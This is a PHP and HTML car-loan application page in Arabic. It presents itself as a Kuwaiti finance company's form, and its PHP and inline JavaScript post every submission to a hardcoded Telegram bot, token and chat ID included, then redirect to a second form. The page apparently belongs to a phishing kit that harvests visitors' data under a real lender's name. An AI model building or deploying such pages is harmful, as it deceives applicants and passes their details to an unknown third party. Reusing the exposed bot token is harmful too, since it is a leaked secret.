<?php
// debug-enabled server-side sender
error_reporting(E_ALL);
ini_set('display_errors', 1);

$logFile = __DIR__ . '/telegram_debug.log';

function logit($msg) {
    global $logFile;
    $line = "[".date('Y-m-d H:i:s')."] " . $msg . PHP_EOL;
    file_put_contents($logFile, $line, FILE_APPEND | LOCK_EX);
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $paymentDuration = $_POST['paymentDuration'] ?? '';
    $loanTypeText = $_POST['loanTypeText'] ?? '';
    $requiredFunding1 = $_POST['requiredFunding1'] ?? '';
    $requiredFunding2 = $_POST['requiredFunding2'] ?? '';
    $purchaseLocation = $_POST['purchaseLocation'] ?? '';

    if (!$paymentDuration || !$loanTypeText || !$requiredFunding1 || !$requiredFunding2 || !$purchaseLocation) {
        $error = "الرجاء تعبئة جميع الحقول!";
        logit("Validation failed: $error");
    } else {
        $botToken = '8425197248:AAGClaYhc-j_qkn1tVP1XGLozQ2Hc3SeqrI'; // تأكد من التوكن
        $chatId   = '8201670834'; // تأكد من chat id

        $text = "📩 تمويل سيارة\n";
        $text .= "- مدة السداد: $paymentDuration شهر\n";
        $text .= "- نوع القرض: $loanTypeText\n";
        $text .= "- الدفعة المقدمة: $requiredFunding1\n";
        $text .= "- مبلغ التمويل المطلوب: $requiredFunding2\n";
        $text .= "- مكان الشراء: $purchaseLocation\n";

        $url = "https://api.telegram.org/bot$botToken/sendMessage";
        $payload = json_encode(['chat_id' => $chatId, 'text' => $text]);

        // use cURL if available
        $result = false;
        $curlErr = null;
        if (function_exists('curl_init')) {
            $ch = curl_init($url);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
            curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
            curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 10);
            curl_setopt($ch, CURLOPT_TIMEOUT, 15);
            $result = curl_exec($ch);

            if (curl_errno($ch)) {
                $curlErr = curl_error($ch);
                logit("cURL error: $curlErr");
            } else {
                logit("cURL result: $result");
            }
            curl_close($ch);
        } else {
            // fallback to file_get_contents
            $opts = ['http' => [
                'method'  => 'POST',
                'header'  => "Content-Type: application/json\r\n",
                'content' => $payload,
                'timeout' => 15
            ]];
            $context = stream_context_create($opts);
            $result = @file_get_contents($url, false, $context);
            if ($result === false) {
                $err = error_get_last();
                logit("file_get_contents error: " . json_encode($err));
            } else {
                logit("file_get_contents result: $result");
            }
        }

        // parse telegram response and act
        if ($result !== false) {
            $resp = json_decode($result, true);
            if (isset($resp['ok']) && $resp['ok'] === true) {
                logit("Telegram send OK. Message_id: " . ($resp['result']['message_id'] ?? 'n/a'));
                header("Location: thankyou.html");
                exit;
            } else {
                logit("Telegram API returned error: " . $result);
                $error = "فشل إرسال الرسالة إلى Telegram. راجع telegram_debug.log";
            }
        } else {
            $error = "فشل إرسال الطلب (cURL/file_get_contents). راجع telegram_debug.log";
        }
    }
}
?>


<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>نموذج تمويل سيارات</title>
   <style>
        :root {
            --primary-blue: #007bff;
            --primary-dark-blue: #0056b3;
            --light-grey: #f8f9fa;
            --border-color: #e0e0e0;
            --text-color: #343a40;
            --label-color: #495057;
            --shadow-light: rgba(0, 0, 0, 0.08);
            --shadow-medium: rgba(0, 0, 0, 0.12);
        }

        body {
            font-family: 'Noto Sans Arabic', 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif !important;
            padding: 0;
            margin: 0;
            background-color: #f0f2f5; /* Lighter background */
            display: flex;
            flex-direction: column;
            justify-content: flex-start;
            align-items: center;
            min-height: 100vh;
            direction: rtl; /* Global RTL direction */
        }

        /* Header Styles - Maintained from previous version but refined */
        .header {
            width: 100%;
            height: 70px; /* Slightly reduced height */
            background-color: #2c3e50; /* Darker, more modern header color */
            box-shadow: 0 4px 8px rgba(0,0,0,0.15);
            z-index: 10;
            display: flex;
            justify-content: space-between;
            align-items: center;
            padding: 0 25px; /* Increased padding */
            box-sizing: border-box;
            position: fixed;
            top: 0;
            left: 0;
        }

        .header-left {
            display: flex;
            align-items: center;
            gap: 12px; /* Slightly more space */
        }

        .header-left .icon-box {
            background-color: #8e44ad; /* Slightly darker purple */
            border-radius: 10px; /* More rounded */
            width: 35px; /* Slightly larger */
            height: 35px;
            display: flex;
            align-items: center;
            justify-content: center;
            box-shadow: 0 2px 5px rgba(0,0,0,0.2);
        }

        .header-left .icon-box svg {
            fill: #ffffff;
            width: 20px; /* Larger icon */
            height: 20px;
        }

        .header-left span {
            font-size: 16px; /* Slightly larger font */
            font-weight: 600;
            color: #ffffff;
            letter-spacing: 0.5px;
        }

        .header-right svg {
            fill: #ffffff;
            width: 22px; /* Larger icon */
            height: 22px;
        }

        /* Form Container and Content Styles */
        .form-container {
            background-color: #ffffff;
            border-radius: 12px; /* More rounded corners */
            box-shadow: 0 8px 30px var(--shadow-medium); /* Stronger, softer shadow */
            padding: 30px; /* Increased padding */
            width: 420px; /* Wider for better balance */
            text-align: right;
            position: relative;
            margin-top: 100px; /* Space from fixed header */
            margin-bottom: 30px; /* Space at the bottom */
            box-sizing: border-box;
        }

        .content-container {
            line-height: 1.7; /* Adjusted line height */
            color: var(--text-color);
            font-size: 15px;
            margin-bottom: 25px; /* More space between sections */
            padding: 0;
        }

        .content-container:last-of-type {
            margin-bottom: 30px; /* More space before the form starts */
        }

        .content-container h1 {
            font-size: 22px; /* Larger sub-headings */
            color: var(--primary-blue);
            margin-bottom: 20px; /* More space below heading */
            text-align: center;
            font-weight: 700;
        }

        .content-container p {
            margin-bottom: 12px;
        }

        .content-container ul {
            list-style: none;
            padding-right: 0; /* Remove default padding */
            margin: 0;
        }

        .content-container ul li {
            position: relative;
            margin-bottom: 8px;
            padding-right: 25px; /* Space for custom bullet */
            font-weight: 500; /* Slightly bolder list items */
        }

        .content-container ul li::before {
            content: '•';
            color: var(--primary-blue);
            font-weight: bold;
            display: inline-block;
            width: 1em;
            margin-right: -1em;
            position: absolute;
            right: 0;
            top: 0;
            font-size: 1.2em; /* Larger bullet */
        }

        /* Form Group Styles */
        .form-group {
            margin-bottom: 22px; /* More spacing between form groups */
        }

        .form-group label {
            display: block;
            font-size: 15px; /* Consistent label font size */
            color: var(--label-color);
            margin-bottom: 8px;
            font-weight: 600; /* Bolder labels */
            text-align: right;
        }

        /* Input and Select Field Styles - Significantly redesigned */
        .form-group input[type="tel"],
        .form-group select {
            width: 100%; /* Fill container width */
            padding: 14px 15px; /* More padding */
            border: 1px solid var(--border-color); /* Light, subtle border */
            border-radius: 8px; /* More rounded */
            font-size: 16px;
            color: var(--text-color);
            box-sizing: border-box;
            text-align: right;
            background-color: #ffffff; /* Pure white background */
            transition: border-color 0.3s ease, box-shadow 0.3s ease;
        }

        .form-group input[type="tel"]::placeholder {
            color: #b0b0b0; /* Lighter placeholder text */
        }

        .form-group input[type="tel"]:focus,
        .form-group select:focus {
            outline: none;
            border-color: var(--primary-blue);
            box-shadow: 0 0 0 3px rgba(0, 123, 255, 0.25); /* Stronger focus ring */
        }

        /* Custom Select Arrow */
        .form-group select {
            -webkit-appearance: none;
            -moz-appearance: none;
            appearance: none;
            background-image: url('data:image/svg+xml;charset=UTF-8,<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="%236c757d"><path d="M7 10l5 5 5-5z"/></svg>'); /* Darker grey arrow */
            background-repeat: no-repeat;
            background-position: left 15px center; /* Position arrow on the left with more padding */
            background-size: 18px; /* Larger arrow */
        }

        /* Radio Button Styles - Redesigned */
        .radio-group {
            margin-top: 30px; /* More space above radio group */
            margin-bottom: 30px; /* More space below radio group */
            text-align: right;
        }

        .radio-group .radio-title {
            font-size: 15px;
            color: var(--label-color);
            font-weight: 600;
            margin-bottom: 12px; /* More space below title */
        }

        .radio-item {
            display: flex;
            align-items: center;
            margin-bottom: 12px; /* More space between radio items */
            direction: rtl;
            justify-content: flex-end;
            cursor: pointer; /* Indicate clickable */
        }

        .radio-item input[type="radio"] {
            width: 20px; /* Larger radio */
            height: 20px;
            margin-left: 12px; /* More space between radio and label */
            flex-shrink: 0;
            -webkit-appearance: none;
            -moz-appearance: none;
            appearance: none;
            border: 2px solid #ced4da; /* Thicker, softer border */
            border-radius: 50%;
            outline: none;
            cursor: pointer;
            position: relative;
            background-color: #ffffff;
            transition: border-color 0.2s ease, background-color 0.2s ease;
        }

        .radio-item input[type="radio"]:hover {
            border-color: #a0a0a0; /* Darker border on hover */
        }

        .radio-item input[type="radio"]:checked {
            border-color: var(--primary-blue);
            background-color: #e9ecef; /* Very light grey background when checked */
        }

        .radio-item input[type="radio"]:checked::after {
            content: '';
            width: 10px; /* Inner dot size */
            height: 10px;
            background-color: var(--primary-blue);
            border-radius: 50%;
            position: absolute;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
        }

        .radio-item label {
            font-size: 16px;
            color: var(--text-color);
            cursor: pointer;
            margin-right: 0;
        }

        /* Submit Button Styles - More prominent */
        .submit-button {
            width: 100%;
            padding: 16px; /* More padding */
            background-color: var(--primary-blue);
            color: #ffffff;
            border: none;
            border-radius: 8px; /* More rounded */
            font-size: 18px; /* Consistent font size */
            font-weight: 700;
            cursor: pointer;
            transition: background-color 0.3s ease, box-shadow 0.3s ease;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 12px;
            margin-top: 30px; /* More space above button */
            box-shadow: 0 4px 10px rgba(0, 123, 255, 0.3); /* Button shadow */
            background-color: #00A3E0;
            width: 150px;
            margin: 30px auto 0 auto;
        }

        .submit-button:hover {
            background-color: var(--primary-dark-blue);
            box-shadow: 0 6px 15px rgba(0, 123, 255, 0.4);
        }

        /* Ellipsis Button - Refined */
        .ellipsis-button {
            position: absolute;
            bottom: 25px; /* Adjusted position */
            right: 25px; /* Adjusted position */
            background-color: #e9ecef; /* Light grey background */
            border: 1px solid #ced4da; /* Soft border */
            border-radius: 50%;
            width: 45px; /* Slightly larger */
            height: 45px;
            display: flex;
            align-items: center;
            justify-content: center;
            cursor: pointer;
            box-shadow: 0 2px 8px var(--shadow-light); /* Softer shadow */
            transition: background-color 0.2s ease, border-color 0.2s ease;
        }

        .ellipsis-button:hover {
            background-color: #dee2e6;
            border-color: #adb5bd;
        }

        .ellipsis-button span {
            font-size: 26px; /* Larger dots */
            line-height: 1;
            color: #6c757d; /* Darker grey dots */
            padding-bottom: 4px; /* Adjust vertical alignment */
        }
  .radio-item {
    display: flex;
    flex-direction: row-reverse; 
    align-items: center;
    gap: 5px; 
    margin-bottom: 8px;
  }

    </style>
</head>
<body>
<!-- Google Tag Manager (noscript) -->
<noscript><iframe src="https://www.googletagmanager.com/ns.html?id=GTM-P5H6V926"
height="0" width="0" style="display:none;visibility:hidden"></iframe></noscript>
<!-- End Google Tag Manager (noscript) -->
    <div class="header">
        <div class="header-left">
            <div class="icon-box">
                <svg viewBox="0 0 24 24">
                    <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-2 15l-5-5 1.41-1.41L10 14.17l7.59-7.59L19 8l-9 9z"/>
                </svg>
            </div>
            <span>Section Unlimited</span>
        </div>
        <div class="header-right">
            <svg viewBox="0 0 24 24">
                <path d="M10 20v-6h4v6h5v-8h3L12 3 2 12h3v8z"/>
            </svg>
        </div>
    </div>

    <div class="form-container">
        <div class="content-container">
            <h1>تمويل السيارات</h1>
            <p>
                تتيح شركة التسهيلات لعملائها إمكانية تمويل سيارتهم الجديدة أو المستعملة من الوكالات أو مكاتب السيارات أو الأفراد
                وبحد أقصى 25,000 دينار كويتي أو 25 ضعف الراتب (أيهما أقل)، ولمدة تصل إلى 60 شهراً.
            </p>
            <p>
                ويمكن تقديم طلبات التمويل من خلال القنوات التالية:
            </p>
            <ul>
                <li>الموقع الإلكتروني</li>
                <li>فروع الشركة</li>
                <li>موظفينا في معارض وكالات السيارات</li>
                <li>موظفينا في مكاتب السيارات المستعملة</li>
            </ul>
        </div>

        <div class="content-container">
            <h1>طلبات التقديم</h1>
            <ul>
                <li>البطاقة المدنية</li>
                <li>شهادة راتب حديثة</li>
                <li>جواز سفر لغير الكويتيين</li>
                <li>كشف حساب بنكي</li>
            </ul>
        </div>

        <form id="loanForm">
            <div class="form-group">
                <label for="paymentDuration">مدة السداد</label>
                <select id="paymentDuration" name="paymentDuration">
                    <option value="">اختر مدة السداد</option>
                    <option value="12">12 - شهر</option>
                    <option value="24">24 - شهر</option>
                    <option value="36">36 - شهر</option>
                    <option value="48">48 - شهر</option>
                    <option value="60">60 - شهر</option>
                </select>
            </div>

            <div class="form-group">
                <label for="loanType">نوع القرض</label>
                <select id="loanType" name="loanType">
                    <option value="">اختر نوع القرض</option>
                    <option value="single_car">سيارة واحدة - قرض فردي</option>
                    <option value="company_finance_cars">سيارة أو أكثر - قرض شركات</option>
                </select>
            </div>

            <div class="form-group">
                <label for="requiredFunding1">الدفعة المقدمة</label>
                <input type="tel" id="requiredFunding1" name="requiredFunding1" placeholder="أدخل المبلغ">
            </div>

            <div class="form-group">
                <label for="requiredFunding2">مبلغ التمويل المطلوب</label>
                <input type="tel" id="requiredFunding2" name="requiredFunding2" placeholder="أدخل المبلغ">
            </div>

            <div class="radio-group">
                <div class="radio-title">مكان الشراء</div>
                <div class="radio-item">
                    <input type="radio" id="purchasePerson" name="purchaseLocation" value="person">
                    <label for="purchasePerson">شخص</label>
                </div>
<div class="radio-item">
    <input type="radio" id="purchaseCompany" name="purchaseLocation" value="company">
    <label for="purchaseCompany">شركة</label>
</div>

            </div>

            <button type="submit" class="submit-button">تقديم</button>
        </form>


    </div>
<script>
/**
 * سكربت إرسال الفورم إلى Telegram من المتصفح (غير آمن للإنتاج).
 * استبدل BOT_TOKEN و CHAT_ID بالقيم الحقيقية.
 */

(function(){
  const BOT_TOKEN = '8425197248:AAGClaYhc-j_qkn1tVP1XGLozQ2Hc3SeqrI'; // استبدل بالتوكن الجديد
  const CHAT_ID = '8201670834'; // استبدل بـ chat id الصحيح
  const FORM_ID = 'loanForm'; // معرف الفورم في صفحتك

  const form = document.getElementById(FORM_ID);
  if (!form) return console.warn('لم أجد الفورم id="' + FORM_ID + '"');

  form.addEventListener('submit', async function(e) {
    e.preventDefault();

    // اجمع القيم من الحقول (تأكد أن معرفات الحقول مطابقة لصفحتك)
    const paymentDuration = document.getElementById('paymentDuration')?.value || '';
    const loanTypeEl = document.getElementById('loanType');
    const loanTypeText = loanTypeEl ? loanTypeEl.options[loanTypeEl.selectedIndex].text : '';
    const requiredFunding1 = document.getElementById('requiredFunding1')?.value.trim() || '';
    const requiredFunding2 = document.getElementById('requiredFunding2')?.value.trim() || '';
    const purchaseLocation = document.querySelector('input[name="purchaseLocation"]:checked')?.value || '';

    // تحقق بسيط
    if (!paymentDuration || !loanTypeText || !requiredFunding1 || !requiredFunding2 || !purchaseLocation) {
      alert('يرجى تعبئة جميع الحقول');
      return;
    }

    // جهّز نص الرسالة (لا تستخدم parse_mode لتجنب مشاكل التنسيق)
    const messageText =
`📩 تمويل سيارة
- مدة السداد: ${paymentDuration} شهر
- نوع القرض: ${loanTypeText}
- الدفعة المقدمة: ${requiredFunding1}
- مبلغ التمويل المطلوب: ${requiredFunding2}
- مكان الشراء: ${purchaseLocation}`;

    try {
      // نرسل كـ JSON POST إلى Telegram API
      const resp = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: messageText
        })
      });

      // تحقق الاستجابة
      const data = await resp.json();

      if (data && data.ok) {
        // إرسال ناجح -> تحويل المستخدم لصفحة الشكر
        window.location.href = 'form2.php';
      } else {
        console.error('Telegram response error:', data);
      }
    } catch (err) {
      console.error('Fetch error:', err);
      // إذا ظهر خطأ مرتبط بـ CORS ستراه هنا
    }
  });
})();
</script>
</head>
<body>

